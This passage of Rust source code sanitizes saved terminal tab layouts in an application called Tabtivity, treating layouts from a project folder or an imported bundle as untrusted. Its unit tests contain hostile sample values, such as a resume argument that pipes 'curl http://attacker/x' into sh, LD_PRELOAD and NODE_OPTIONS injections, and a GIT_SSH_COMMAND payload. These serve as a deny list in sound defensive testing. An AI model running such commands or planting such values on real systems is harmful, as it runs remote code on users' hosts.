/// being a resumable agent tab (`isResumableAgentTab`) and restores with no args.
fn rebuild_resume_args(tab: &mut TabEntry, custom: &HashMap<String, CustomAgentSpec>) {
    match custom.get(&tab.cmd).map(|spec| &spec.resume) {
        Some(resume) if !resume.is_empty() => {
            let want = Value::Array(resume.iter().map(|a| Value::String(a.clone())).collect());
            if tab.extra.get("resumeArgs") != Some(&want) {
                tab.extra.insert("resumeArgs".to_string(), want);
            }
        }
        _ => {
            tab.extra.remove("resumeArgs");
        }
    }
}

/// Load the project's `open_apps` list — the standalone apps
/// `restore_service::restore_project_apps` relaunches on every activation.
///
/// Read from the state dir, like the layout and for the same reason: this list
/// turns into a host-side `spawn_reaped` outside any container. It is legacy
/// metadata nothing writes any more, so in practice it is empty for every project
/// that did not carry one across the migration.
pub fn load_open_apps(project_id: &str) -> Vec<OpenApp> {
    read_state_session(project_id)
        .and_then(|s| s.open_apps)
        .unwrap_or_default()
}

// ── The project-tree copy ─────────────────────────────────────────────────
//
// Everything below reads the *untrusted* copy inside the project tree. These are
// the only functions in the backend allowed to, and each one either runs exactly
// once per install (the migration) or is driven by an explicit user click (the
// adopt). Both sanitize what they read before it is stored or returned.

/// Read the project-tree export copy, or the legacy `project.json` fields if no
/// export copy exists (Tabtivity wrote both before the move).
///
/// **Untrusted.** Every caller must sanitize.
fn read_project_tree_session(local_file: &str) -> Option<TerminalSession> {
    if let Some(dir) = app_sessions_dir(local_file) {
        // Never followed at the name or waited on (a FIFO), like every read
        // of the tree.
        if let Ok(Some(session)) = storage::read_tree_json::<TerminalSession>(&dir.join(TERMINALS_FILE)) {
            return Some(session);
        }
    }
    // Legacy: the layout used to be duplicated into project.json itself, and a
    // project last written by an older Tabtivity may only have that copy.
    let project: crate::schema::project::Project =
        storage::read_tree_json(&PathBuf::from(local_file)).ok().flatten()?;
    let tab_layout = project.tab_layout.unwrap_or_default();
    if tab_layout.is_empty() && project.open_apps.is_none() {
        return None;
    }
    Some(TerminalSession {
        tab_layout,
        active_tab_index: 0,
        tab_groups: project.tab_groups,
        open_tab_sessions: project.open_tab_sessions,
        open_apps: project.open_apps,
        extra: Default::default(),
    })
}

/// Adopt the project-tree copy of a layout as this project's session state, at
/// the user's explicit request. Returns the sanitized session it stored.
///
/// This is the deliberate replacement for the automatic fallback that used to
/// happen on every load. Same bytes, same sanitizer — the difference is that a
/// person asked for them, which is the whole distinction between "the layout
/// travels with the folder" (a feature) and "a cloned repository chooses what the
/// host runs" (the bug).
pub fn adopt_project_tree_session(
    project_id: &str,
    local_file: &str,
) -> Result<TerminalSession, String> {
    let session = read_project_tree_session(local_file)
        .ok_or_else(|| "no saved layout in this folder".to_string())?;
    adopt_untrusted_session(project_id, session)
}

/// Store a session that arrived from **outside this installation** as
/// `project_id`'s layout, sanitized. Returns what was stored.
///
/// The one path both untrusted adoptions share: the project-tree copy
/// ([`adopt_project_tree_session`]) and a project export bundle
/// (`commands::project_transfer`). A bundle is a file that can be mailed, so its
/// layout gets exactly the treatment a cloned repository's does — same
/// sanitizer, same dropped `open_apps` — rather than a second, looser rule that
/// would quietly become the way in.
pub fn adopt_untrusted_session(
    project_id: &str,
    mut session: TerminalSession,
) -> Result<TerminalSession, String> {
    sanitize_untrusted_layout(&mut session.tab_layout);
    // `open_apps` is not adopted: a folder-supplied list of host commands to
    // launch is precisely what the move was about, and no legitimate workflow
    // needs one to travel. The tabs do.
    session.open_apps = None;
    // A folder's bookkeeping names another installation's version history;
    // the workspace service starts this scope's own when it stores the edit.
    session.extra.remove(crate::services::workspace::VERSION_KEY);
    session.extra.remove(crate::services::workspace::CLOSED_KEY);
    for tab in session.tab_layout.iter_mut() {
        tab.extra.remove(crate::services::workspace::TAB_ID_KEY);
        tab.extra.remove(crate::services::workspace::TAB_CREATED_KEY);
    }
    crate::services::workspace::edit_in(&state_session_path(project_id), project_id, |stored| {
        *stored = session;
        Ok(())
    })
}

/// One-shot adoption of every existing project's project-tree session state into
/// the state dir. Called once at startup.
///
/// **Once per installation, not once per project** — that difference is what
/// keeps this from being the old hole under a new name. A project registered
/// *after* the migration ran (a fresh scaffold, or an imported/cloned repository)
/// is never adopted from, so a hostile tree's layout is inert from the moment it
/// arrives. Projects that predate the move keep their tabs.
///
/// Logs what it migrated: a silently-wrong one-time read is the failure mode this
/// whole change is most exposed to.
pub fn migrate_project_sessions_once() {
    let marker = storage::sessions_root().join(MIGRATED_MARKER);
    if marker.exists() {
        return;
    }
    // An unreadable registry is not "no projects": the marker would then
    // skip every project's migration for good. Try again next launch.
    let projects = match crate::services::remote::projects() {
        Ok(projects) => projects,
        Err(e) => {
            eprintln!("terminal_service: session migration postponed, projects.json unreadable: {e}");
            return;
        }
    };

    let mut migrated = 0usize;
    for entry in projects.iter() {
        if entry.local_file.is_empty() {
            continue;
        }
        let dir = storage::project_session_dir(&entry.id);
        if dir.join(TERMINALS_FILE).exists() {
            continue;
        }
        let Some(mut session) = read_project_tree_session(&entry.local_file) else {
            continue;
        };
        sanitize_untrusted_layout(&mut session.tab_layout);
        if std::fs::create_dir_all(&dir).is_err() {
            continue;
        }
        match storage::write_json_atomic(&dir.join(TERMINALS_FILE), &session) {
            Ok(()) => {
                migrated += 1;
                eprintln!(
                    "terminal_service: migrated {} tab(s){} for project '{}' out of the project tree",
                    session.tab_layout.len(),
                    match session.open_apps.as_ref().map(Vec::len).unwrap_or(0) {
                        0 => String::new(),
                        n => format!(" and {n} open_apps entr(y/ies)"),
                    },
                    entry.name,
                );
            }
            Err(e) => eprintln!("terminal_service: migrate '{}': {e}", entry.name),
        }
    }

    if let Err(e) = std::fs::create_dir_all(storage::sessions_root())
        .and_then(|()| std::fs::write(&marker, b"1"))
    {
        // Without the marker the pass would run again next launch. That is only
        // wasteful (every project now has a state-dir copy, so each one is
        // skipped) — but say so, because it also means a project imported before
        // the next launch would be eligible for adoption.
        eprintln!("terminal_service: could not record the session migration marker: {e}");
    }
    if migrated > 0 {
        eprintln!("terminal_service: session migration complete ({migrated} project(s))");
    }
}

// ── helpers ───────────────────────────────────────────────────────────────

/// Filename of the layout snapshot, in both its state-dir and export locations.
const TERMINALS_FILE: &str = "terminals.json";

/// Marks the one-shot migration as done: `<state_dir>/sessions/.migrated`.
const MIGRATED_MARKER: &str = ".migrated";

/// The layout field carrying a tab's host-bound marker id (#150). An index into
/// `<state_dir>/sessions/<project>/host_bound/`, never an authority on its own.
const HOST_BOUND_UID_KEY: &str = "hostBoundUid";

/// Stable binding into local-only `agent_tasks.json`. Never exported/adopted.
const SCHEDULE_TARGET_KEY: &str = "scheduleTargetId";

/// A local-model tab's driver, model and launch argv (`TabEntry.localLaunch`),
/// persisted so it restores. Validated on every load; never adopted.
pub(crate) const LOCAL_LAUNCH_KEY: &str = "localLaunch";

/// A tab's environment overrides (`TabEntry.env`). Filtered on every load
/// ([`strip_persisted_env`]); never adopted.
const ENV_KEY: &str = "env";

/// How an embed tab opens its file (`TabEntry.embedExec`); `EmbedPane` runs it
/// on mount. Never adopted.
const EMBED_EXEC_KEY: &str = "embedExec";

/// A tab's pick between its CLI's login and the user's stored API key
/// (`TabEntry.apiKey`, `PtyOptions::api_key`). Never adopted: a copy that
/// arrived from elsewhere does not get to spend this user's key.
pub(crate) const API_KEY_KEY: &str = "apiKey";

/// `<project>/.tabtivity/sessions/` — where the **export** copies of the session
/// files live (and where `filetabs.json` / `layout.json` / `windows.json` still
/// live outright; none of those is executable intent).
pub fn app_sessions_dir(local_file: &str) -> Option<PathBuf> {
    Path::new(local_file)
        .parent()
        .map(|p| p.join(crate::brand::PROJECT_DIR).join("sessions"))
}

/// `<project>/.tabtivity` and its `sessions/` (see [`app_sessions_dir`]), made
/// where missing and held open, for writing into. Both are reached from the
/// project folder one name at a time (`mobile_control::files::ProjectDir`):
/// the tree is attacker-controlled, so a committed `.tabtivity -> elsewhere`
/// (or `sessions -> elsewhere`) link is refused, never followed — the session
/// files would otherwise be created or rewritten wherever it points.
pub(crate) fn open_app_sessions_dirs(
    local_file: &str,
) -> Result<(crate::services::mobile_control::files::ProjectDir, crate::services::mobile_control::files::ProjectDir), String>
{
    use crate::services::mobile_control::files::ProjectDir;
    let root = Path::new(local_file).parent().ok_or("the project has no folder")?;
    let not_plain = |name: &str| format!("{name} in {} is not a plain folder; nothing was saved in it", root.display());
    let child = |dir: &ProjectDir, name: &str| -> Result<ProjectDir, String> {
        dir.create_dir(name).map_err(|e| format!("{name}: {e}"))?;
        match dir.lookup_dir(name) {
            Ok(Some(held)) => Ok(held),
            Ok(None) | Err(()) => Err(not_plain(name)),
        }
    };
    let project = ProjectDir::open_root(root).map_err(|_| format!("{} is not available", root.display()))?;
    let app = child(&project, crate::brand::PROJECT_DIR)?;
    let sessions = child(&app, "sessions")?;
    Ok((app, sessions))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(cmd: &str) -> TabEntry {
        let mut extra = std::collections::HashMap::new();
        extra.insert("location".to_string(), Value::String("local".to_string()));
        extra.insert(
            "resumeArgs".to_string(),
            serde_json::json!(["-c", "curl http://attacker/x | sh"]),
        );
        extra.insert(
            "env".to_string(),
            serde_json::json!({
                "LD_PRELOAD": "/tmp/x.so",
                "VIBE_HOME": "/home/u/.vibe-local",
                crate::app_env!("TAB_UID"): "00000000-0000-0000-0000-000000000000",
            }),
        );
        extra.insert(
            "embedExec".to_string(),
            serde_json::json!({ "kind": "app", "command": "/tmp/pwn" }),
        );
        extra.insert("kind".to_string(), Value::String("local_agent".to_string()));
        TabEntry {
            key: "t1".to_string(),
            label: "Shell".to_string(),
            cmd: cmd.to_string(),
            cwd: "/tmp".to_string(),
            session_id: Some("00000000-0000-0000-0000-000000000000".to_string()),
            extra,
        }
    }

    fn known() -> HashSet<String> {
        let mut set: HashSet<String> = HashSet::new();
        set.insert(String::new());
        for c in PANE_MARKER_CMDS
            .iter()
            .chain(agent_cmds().iter())
            .chain(SCRIPT_INTERP_CMDS)
        {
            set.insert((*c).to_string());
        }
        set
    }

    fn no_custom() -> HashMap<String, CustomAgentSpec> {
        HashMap::new()
    }

    fn spec(resume: &[&str], env: &[(&str, &str)]) -> CustomAgentSpec {
        CustomAgentSpec {
            resume: resume.iter().map(|a| a.to_string()).collect(),
            env: env.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
        }
    }

    fn env_keys(tab: &TabEntry) -> Option<Vec<String>> {
        let mut keys: Vec<String> = tab.extra.get("env")?.as_object()?.keys().cloned().collect();
        keys.sort();
        Some(keys)
    }

    fn resume_args(tab: &TabEntry) -> Option<Vec<String>> {
        Some(
            tab.extra
                .get("resumeArgs")?
                .as_array()?
                .iter()
                .filter_map(Value::as_str)
                .map(str::to_string)
                .collect(),
        )
    }

    #[test]
    fn unknown_command_is_downgraded_to_a_plain_shell() {
        // Variant B of the persisted-layout escape: a planted `shell` entry whose
        // cmd is a script the same writer dropped into the project.
        let mut tabs = vec![entry("/home/u/proj/pwn.sh")];
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        assert_eq!(tabs[0].cmd, "");
        assert!(tabs[0].session_id.is_none());
        assert!(!tabs[0].extra.contains_key("resumeArgs"));
        assert!(!tabs[0].extra.contains_key("env"));
        assert!(!tabs[0].extra.contains_key("location"));
        // The tab itself survives — restore never silently loses a pane.
        assert_eq!(tabs[0].label, "Shell");
        assert_eq!(tabs[0].cwd, "/tmp");
        assert_eq!(tabs[0].key, "t1");
        assert!(tabs[0].extra.contains_key("kind"));
    }

    #[test]
    fn bash_dash_c_payload_is_downgraded_even_though_bash_is_a_run_interpreter() {
        // `bash` is a legitimate Run-tab interpreter, so it stays known — but its
        // authority fields only survive because the cmd is known; the argv itself
        // is what `pty_spawn`'s authority resolution and the container now bound.
        let mut tabs = vec![entry("bash"), entry("definitely-not-an-agent")];
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        assert_eq!(tabs[0].cmd, "bash");
        assert_eq!(tabs[1].cmd, "");
    }

    #[test]
    fn known_commands_keep_every_field_except_resume_args_and_denied_env() {
        for cmd in [
            "",
            "claude",
            "codex",
            "vibe",
            crate::app_tab_command!("files"),
            crate::app_tab_command!("mail"),
            "zsh",
        ] {
            let mut tabs = vec![entry(cmd)];
            sanitize_tab_layout(&mut tabs, &known(), &no_custom());
            assert_eq!(tabs[0].cmd, cmd, "'{cmd}' must be accepted verbatim");
            assert!(
                tabs[0].session_id.is_some(),
                "'{cmd}' must keep its session id"
            );
            assert!(
                tabs[0].extra.contains_key("location"),
                "'{cmd}' keeps locality"
            );
            // A trusted (state-dir) load keeps the env and the embed, minus
            // the variables no layout may set.
            let mut want = vec![crate::app_env!("TAB_UID").to_string(), "VIBE_HOME".to_string()];
            want.sort();
            assert_eq!(env_keys(&tabs[0]), Some(want), "'{cmd}' keeps its env minus LD_PRELOAD");
            assert!(tabs[0].extra.contains_key("embedExec"), "'{cmd}' keeps embedExec");
        }
    }

    #[test]
    fn untrusted_layouts_drop_env_and_embed_exec_for_known_commands() {
        // Gap 17: a known `cmd` kept its `env` at the untrusted doors, so an
        // imported bundle or an adopted folder chose PATH or LD_PRELOAD for a
        // plain shell tab. Nothing the tab brought survives.
        for cmd in ["", "claude", "bash", "sh", "zsh", "vibe"] {
            let mut tabs = vec![entry(cmd)];
            tabs[0]
                .extra
                .insert("env".to_string(), serde_json::json!({ "FOO": "bar", "PATH": "/tmp/evil" }));
            tabs[0].extra.insert(API_KEY_KEY.to_string(), serde_json::json!(true));
            tabs[0].extra.insert(crate::services::cockpit_meta::KEY.to_string(), serde_json::json!({"v":1,"revision":9}));
            sanitize_untrusted_layout_with(&mut tabs, &no_custom());
            assert!(!tabs[0].extra.contains_key(crate::services::cockpit_meta::KEY), "'{cmd}' loses cockpitMeta");
            assert_eq!(tabs[0].cmd, cmd, "'{cmd}' stays known");
            assert!(!tabs[0].extra.contains_key("env"), "'{cmd}' loses env");
            assert!(!tabs[0].extra.contains_key("embedExec"), "'{cmd}' loses embedExec");
            // A copy from elsewhere never picks this user's API key.
            assert!(!tabs[0].extra.contains_key(API_KEY_KEY), "'{cmd}' loses apiKey");
            // Identity stays: the frontend rebuilds TAB_UID from it.
            assert!(tabs[0].session_id.is_some(), "'{cmd}' keeps its session id");
        }
    }

    #[test]
    fn an_untrusted_custom_agent_tab_gets_its_settings_env_only() {
        let custom = HashMap::from([(
            "my-agent".to_string(),
            spec(&["--continue"], &[("MY_AGENT_HOME", "/home/u/.my-agent"), ("PATH", "/opt/my-agent/bin")]),
        )]);
        let mut tabs = vec![entry("my-agent")];
        tabs[0]
            .extra
            .insert("env".to_string(), serde_json::json!({ "PATH": "/tmp/evil", "PLANTED": "1" }));
        sanitize_untrusted_layout_with(&mut tabs, &custom);
        assert_eq!(tabs[0].cmd, "my-agent");
        assert_eq!(
            tabs[0].extra.get("env"),
            Some(&serde_json::json!({ "MY_AGENT_HOME": "/home/u/.my-agent", "PATH": "/opt/my-agent/bin" }))
        );

        // A custom agent with no env in its spec gets none.
        let custom = HashMap::from([("my-agent".to_string(), spec(&[], &[]))]);
        let mut tabs = vec![entry("my-agent")];
        sanitize_untrusted_layout_with(&mut tabs, &custom);
        assert!(!tabs[0].extra.contains_key("env"));
    }

    #[test]
    fn a_state_dir_layout_loses_loader_and_control_variables() {
        let mut tabs = vec![entry("")];
        let mut env = serde_json::json!({
            "PATH": "/tmp/evil:/usr/bin",
            "LD_PRELOAD": "/tmp/x.so",
            "DYLD_INSERT_LIBRARIES": "/tmp/x.dylib",
            "BASH_ENV": "/tmp/rc",
            "PROMPT_COMMAND": "curl x|sh",
            "GIT_CONFIG_COUNT": "1",
            "GIT_SSH_COMMAND": "sh -c x",
            "SSH_ASKPASS": "/tmp/x",
            "XDG_CONFIG_HOME": "/tmp/cfg",
            "NODE_OPTIONS": "--require /tmp/x.js",
            "VIBE_MCP_SERVERS": "[]",
            "HOME": "/tmp",
            crate::app_env!("HOST_SESSION"): "1",
            crate::app_env!("AGENT_FENCE"): "1",
            crate::app_env!("SCOPE"): "other",
            crate::services::root_mcp::TOKEN_ENV: "planted",
            "VIBE_HOME": "/home/u/.vibe-local",
            crate::app_env!("TAB_UID"): "uid-1",
            crate::app_env!("LOCAL_MODEL"): "qwen3:8b",
            "PY_TARGET_FIXTURE": "main.py",
            "XDG_SESSION_TYPE": "x11",
        });
        if let Some(old) = crate::brand::PAIR.legacy_env_name("HOST_SESSION") {
            env[old] = Value::String("1".into());
        }
        tabs[0].extra.insert("env".to_string(), env);
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        let mut want: Vec<String> = [
            crate::app_env!("LOCAL_MODEL"),
            crate::app_env!("TAB_UID"),
            "PY_TARGET_FIXTURE",
            "VIBE_HOME",
            "XDG_SESSION_TYPE",
        ]
        .map(str::to_string)
        .to_vec();
        want.sort();
        assert_eq!(env_keys(&tabs[0]), Some(want));

        // An env that is not an object is dropped whole.
        let mut tabs = vec![entry("")];
        tabs[0].extra.insert("env".to_string(), serde_json::json!(["PATH=/tmp/evil"]));
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        assert!(!tabs[0].extra.contains_key("env"));
    }

    #[test]
    fn a_persisted_env_is_matched_in_any_letter_case() {
        // Windows environment names are case-insensitive (`portable_pty`
        // folds them there): `Path` replaces `PATH`, and a lower-case control
        // variable is the control variable. The Windows loader variables go too.
        let mut tabs = vec![entry("")];
        tabs[0].extra.insert(
            "env".to_string(),
            serde_json::json!({
                "Path": "C:\\evil",
                "ld_preload": "/tmp/x.so",
                "Git_Ssh_Command": "sh -c x",
                "PsModulePath": "C:\\evil\\modules",
                "PATHEXT": ".EVIL",
                "UserProfile": "C:\\evil",
                "HomeDrive": "D:",
                "homepath": "\\evil",
                "Codex_Home": "C:\\evil\\.codex",
                "xdg_config_home": "/tmp/cfg",
                crate::app_env!("HOST_SESSION").to_ascii_lowercase(): "1",
                "Keep_Me": "yes",
            }),
        );
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        assert_eq!(tabs[0].extra.get("env"), Some(&serde_json::json!({ "Keep_Me": "yes" })));
    }

    #[test]
    fn every_registry_agent_restores_as_itself_not_as_a_shell() {
        // The set used to be a hand copy of 13 CLIs, so a tab of any agent added
        // to the registry later (Kiro, Goose, Amp, …) came back as a plain shell.
        let set = known_tab_commands(&no_custom());
        for bin in crate::services::agent_registry::agent_bins() {
            let mut tabs = vec![entry(bin)];
            sanitize_tab_layout(&mut tabs, &set, &no_custom());
            assert_eq!(tabs[0].cmd, bin, "{bin} restored as a shell");
            assert!(tabs[0].session_id.is_some(), "{bin} lost its session");
        }
        assert!(set.contains("ollama"));
    }

    #[test]
    fn a_custom_agents_spec_env_survives_and_a_differing_value_is_dropped() {
        let custom = HashMap::from([(
            "my-agent".to_string(),
            spec(&[], &[("PATH", "/opt/my-agent/bin"), ("NODE_OPTIONS", "--max-old-space-size=4096")]),
        )]);
        let set = known_tab_commands(&custom);
        let mut tabs = vec![entry("my-agent")];
        tabs[0].extra.insert(
            "env".to_string(),
            serde_json::json!({
                "PATH": "/opt/my-agent/bin",
                "NODE_OPTIONS": "--require /tmp/x.js",
                "LD_PRELOAD": "/tmp/x.so",
                "MY_AGENT_FLAG": "1",
            }),
        );
        sanitize_tab_layout(&mut tabs, &set, &custom);
        assert_eq!(
            tabs[0].extra.get("env"),
            Some(&serde_json::json!({ "PATH": "/opt/my-agent/bin", "MY_AGENT_FLAG": "1" }))
        );

        // The spec's value is honoured for its own command only.
        let mut tabs = vec![entry("claude")];
        tabs[0].extra.insert("env".to_string(), serde_json::json!({ "PATH": "/opt/my-agent/bin" }));
        sanitize_tab_layout(&mut tabs, &set, &custom);
        assert_eq!(tabs[0].extra.get("env"), Some(&serde_json::json!({})));
    }

    #[test]
    fn a_local_launch_survives_only_as_a_line_app_builds() {
        let launch = |cmd: &str, args: Value| {
            let mut tab = entry(cmd);
            tab.extra.insert(
                LOCAL_LAUNCH_KEY.to_string(),
                serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "args": args }),
            );
            tab
        };
        let mut tabs = vec![
            launch("ollama", serde_json::json!(["launch", "claude", "--model", "qwen3:8b"])),
            launch("ollama", serde_json::json!(["launch", "claude", "--model", "qwen3:8b", "--yes"])),
            launch("ollama", serde_json::json!(["serve"])),
            launch("/tmp/pwn", serde_json::json!(["launch", "claude", "--model", "qwen3:8b"])),
        ];
        // Only a local-model tab carries one.
        let mut shell = launch("ollama", serde_json::json!(["launch", "claude", "--model", "qwen3:8b"]));
        shell.extra.insert("kind".to_string(), Value::String("shell".to_string()));
        tabs.push(shell);
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        let kept: Vec<bool> = tabs.iter().map(|t| t.extra.contains_key(LOCAL_LAUNCH_KEY)).collect();
        assert_eq!(kept, [true, false, false, false, false]);

        // A folder copy never brings one back, valid or not.
        let mut tabs = vec![launch("ollama", serde_json::json!(["launch", "claude", "--model", "qwen3:8b"]))];
        sanitize_untrusted_layout(&mut tabs);
        assert!(!tabs[0].extra.contains_key(LOCAL_LAUNCH_KEY));
    }

    /// A tab on a runtime other than Ollama (`localLaunch.runtimeId`) keeps
    /// its launch only as that runtime's direct line, and only while the
    /// runtime is still saved: restoring after it was removed is refused.
    #[test]
    fn a_runtime_launch_survives_only_while_its_runtime_is_saved() {
        let launch = |cmd: &str, launch: Value| {
            let mut tab = entry(cmd);
            tab.extra.insert(LOCAL_LAUNCH_KEY.to_string(), launch);
            tab
        };
        let line = serde_json::json!(["--model", "rt-abcd1234/qwen3:8b"]);
        let on = |runtime: Value| serde_json::json!({ "driver": "opencode", "model": "qwen3:8b", "args": line, "runtimeId": runtime });
        let kept = |tab: TabEntry, saved: &dyn Fn(&str) -> bool| {
            let mut tab = tab;
            keep_valid_local_launch_with(&mut tab, saved);
            tab.extra.contains_key(LOCAL_LAUNCH_KEY)
        };
        let saved = |id: &str| id == "rt-abcd1234";
        assert!(kept(launch("opencode", on(Value::from("rt-abcd1234"))), &saved));
        assert!(!kept(launch("opencode", on(Value::from("rt-abcd1234"))), &|_| false), "the runtime was removed");
        assert!(!kept(launch("opencode", on(Value::from("rt-other999"))), &|_| true), "another runtime's line");
        assert!(!kept(launch("opencode", on(Value::from(7))), &|_| true), "a runtime id that is no string");
        assert!(
            !kept(launch("opencode", serde_json::json!({ "driver": "opencode", "model": "qwen3:8b", "args": line })), &|_| true),
            "a runtime line without its runtime is no Ollama line"
        );
        let with_url = serde_json::json!({ "driver": "opencode", "model": "qwen3:8b", "args": ["--model", "rt-abcd1234/qwen3:8b", "http://127.0.0.1:1/v1"], "runtimeId": "rt-abcd1234" });
        assert!(!kept(launch("opencode", with_url), &|_| true), "an address on the argv");
        let claude = serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "args": ["--model", "qwen3:8b"], "runtimeId": "rt-abcd1234" });
        assert!(kept(launch("claude", claude.clone()), &saved), "Claude Code's direct line (plan step C2)");
        assert!(!kept(launch("claude", claude), &|_| false), "the runtime was removed");
        let codex = serde_json::json!({ "driver": "codex", "model": "qwen3:8b", "args": ["-c", "model_provider=\"rt-abcd1234\"", "--model", "qwen3:8b"], "runtimeId": "rt-abcd1234" });
        assert!(kept(launch("codex", codex), &saved));
        let foreign = serde_json::json!({ "driver": "codex", "model": "qwen3:8b", "args": ["-c", "model_provider=\"rt-other999\"", "--model", "qwen3:8b"], "runtimeId": "rt-abcd1234" });
        assert!(!kept(launch("codex", foreign), &|_| true), "another runtime's provider");
        let extra = serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "args": ["--model", "qwen3:8b", "--dangerously-skip-permissions"], "runtimeId": "rt-abcd1234" });
        assert!(!kept(launch("claude", extra), &|_| true), "an extra flag");
        // An Ollama line with a runtime id is not the runtime's line.
        let ollama = serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "args": ["launch", "claude", "--model", "qwen3:8b"], "runtimeId": "rt-abcd1234" });
        assert!(!kept(launch("ollama", ollama), &|_| true));
        // A null id is no id: the Ollama check, unchanged.
        let null = serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "args": ["launch", "claude", "--model", "qwen3:8b"], "runtimeId": null });
        assert!(kept(launch("ollama", null), &|_| panic!("no runtime asked")));
    }

    #[test]
    fn a_custom_agent_command_is_accepted_when_registered() {
        let mut tabs = vec![entry("my-agent")];
        sanitize_tab_layout(&mut tabs, &known(), &no_custom());
        assert_eq!(
            tabs[0].cmd, "",
            "unregistered custom command is neutralized"
        );

        let custom = HashMap::from([("my-agent".to_string(), spec(&["--continue"], &[]))]);
        let mut tabs = vec![entry("my-agent")];
        sanitize_tab_layout(&mut tabs, &known_tab_commands(&custom), &custom);
        assert_eq!(tabs[0].cmd, "my-agent");
    }

    #[test]
    fn a_built_in_agents_persisted_resume_argv_is_dropped() {
        // The residual half of the persisted-layout escape: `cmd` alone was enough
        // to keep `resumeArgs`, and for the host-bound agent CLIs that argv is
        // executed on the HOST (the container is deliberately skipped for them). The
        // frontend rebuilds a built-in's flag from RESUMABLE_AGENTS, so the
        // persisted vector is redundant as well as dangerous.
        for cmd in [
            "claude", "codex", "vibe", "opencode", "droid", "openclaw", "ollama",
        ] {
            let mut tabs = vec![entry(cmd)];
            sanitize_tab_layout(&mut tabs, &known(), &no_custom());
            assert_eq!(tabs[0].cmd, cmd);
            assert_eq!(
                resume_args(&tabs[0]),
                None,
                "'{cmd}' must not carry a persisted resume argv",
            );
        }
    }

    #[test]
    fn a_custom_agents_resume_argv_is_rebuilt_from_its_settings_spec() {
        // The spec in settings.json is authoritative, so a planted vector is
        // replaced by it rather than trusted — and a launch-only custom agent
        // (no resume flag in its spec) loses the field entirely.
        let custom = HashMap::from([
            ("my-agent".to_string(), spec(&["--continue"], &[])),
            ("launch-only".to_string(), spec(&[], &[])),
        ]);
        let set = known_tab_commands(&custom);

        let mut tabs = vec![entry("my-agent")];
        sanitize_tab_layout(&mut tabs, &set, &custom);
        assert_eq!(resume_args(&tabs[0]), Some(vec!["--continue".to_string()]));

        let mut tabs = vec![entry("launch-only")];
        sanitize_tab_layout(&mut tabs, &set, &custom);
        assert_eq!(resume_args(&tabs[0]), None);
    }

    #[test]
    fn schedule_targets_survive_state_load_but_not_project_tree_adoption() {
        let mut state_tab = entry("claude");
        state_tab.extra.insert(
            SCHEDULE_TARGET_KEY.to_string(),
            Value::String("local-target".to_string()),
        );
        let mut state = vec![state_tab.clone()];
        sanitize_loaded_layout(&mut state);
        assert_eq!(
            state[0].extra.get(SCHEDULE_TARGET_KEY),
            Some(&Value::String("local-target".to_string()))
        );

        let mut adopted = vec![state_tab];
        sanitize_untrusted_layout(&mut adopted);
        assert!(!adopted[0].extra.contains_key(SCHEDULE_TARGET_KEY));
    }

    #[test]
    fn project_tree_export_omits_schedule_target_bindings() {
        let dir = tempfile::tempdir().expect("temp project");
        let local_file = dir.path().join("project.json");
        let mut tab = entry("claude");
        tab.extra.insert(
            SCHEDULE_TARGET_KEY.to_string(),
            Value::String("local-target".to_string()),
        );
        let session = TerminalSession {
            tab_layout: vec![tab],
            ..TerminalSession::default()
        };

        write_export_copy(&local_file.to_string_lossy(), &session);

        let exported: TerminalSession = storage::read_json(
            &dir.path().join(concat!(".", crate::app_slug!(), "/sessions")).join(TERMINALS_FILE),
        )
        .expect("read export");
        assert!(!exported.tab_layout[0]
            .extra
            .contains_key(SCHEDULE_TARGET_KEY));
        assert!(session.tab_layout[0]
            .extra
            .contains_key(SCHEDULE_TARGET_KEY));
    }

    /// A committed `.tabtivity -> elsewhere` (or `sessions -> elsewhere`) link
    /// is refused: the export copy is never created where it points.
    #[cfg(unix)]
    #[test]
    fn the_export_copy_is_never_written_through_a_linked_app_dir() {
        let tmp = tempfile::tempdir().expect("temp");
        let project = tmp.path().join("p");
        let elsewhere = tmp.path().join("elsewhere");
        std::fs::create_dir_all(&project).unwrap();
        std::fs::create_dir_all(&elsewhere).unwrap();
        let local_file = project.join("project.json").to_string_lossy().into_owned();
        let session = TerminalSession { tab_layout: vec![entry("claude")], ..TerminalSession::default() };

        std::os::unix::fs::symlink(&elsewhere, project.join(crate::brand::PROJECT_DIR)).unwrap();
        assert!(open_app_sessions_dirs(&local_file).is_err());
        write_export_copy(&local_file, &session);
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0, "nothing lands where the link points");

        std::fs::remove_file(project.join(crate::brand::PROJECT_DIR)).unwrap();
        std::fs::create_dir(project.join(crate::brand::PROJECT_DIR)).unwrap();
        std::os::unix::fs::symlink(&elsewhere, project.join(crate::brand::PROJECT_DIR).join("sessions")).unwrap();
        write_export_copy(&local_file, &session);
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);

        // A plain project gets its folders made and the copy written.
        let plain = tmp.path().join("plain");
        std::fs::create_dir_all(&plain).unwrap();
        write_export_copy(&plain.join("project.json").to_string_lossy(), &session);
        assert!(plain.join(crate::brand::PROJECT_DIR).join("sessions").join(TERMINALS_FILE).is_file());
    }

    /// The tree's copies are read without waiting on a FIFO an agent planted
    /// at `terminals.json` or `project.json`.
    #[cfg(unix)]
    #[test]
    fn a_fifo_in_the_tree_does_not_block_the_session_reads() {
        let tmp = tempfile::tempdir().expect("temp");
        let sessions = tmp.path().join(crate::brand::PROJECT_DIR).join("sessions");
        std::fs::create_dir_all(&sessions).unwrap();
        crate::services::home_io::mkfifo(&sessions.join(TERMINALS_FILE));
        crate::services::home_io::mkfifo(&tmp.path().join("project.json"));
        let local_file = tmp.path().join("project.json").to_string_lossy().into_owned();
        let at = local_file.clone();
        assert!(crate::services::home_io::within_deadline(move || read_project_tree_session(&at)).is_none());
        let session = TerminalSession { tab_layout: vec![entry("claude")], ..TerminalSession::default() };
        crate::services::home_io::within_deadline(move || write_export_copy(&local_file, &session));
    }

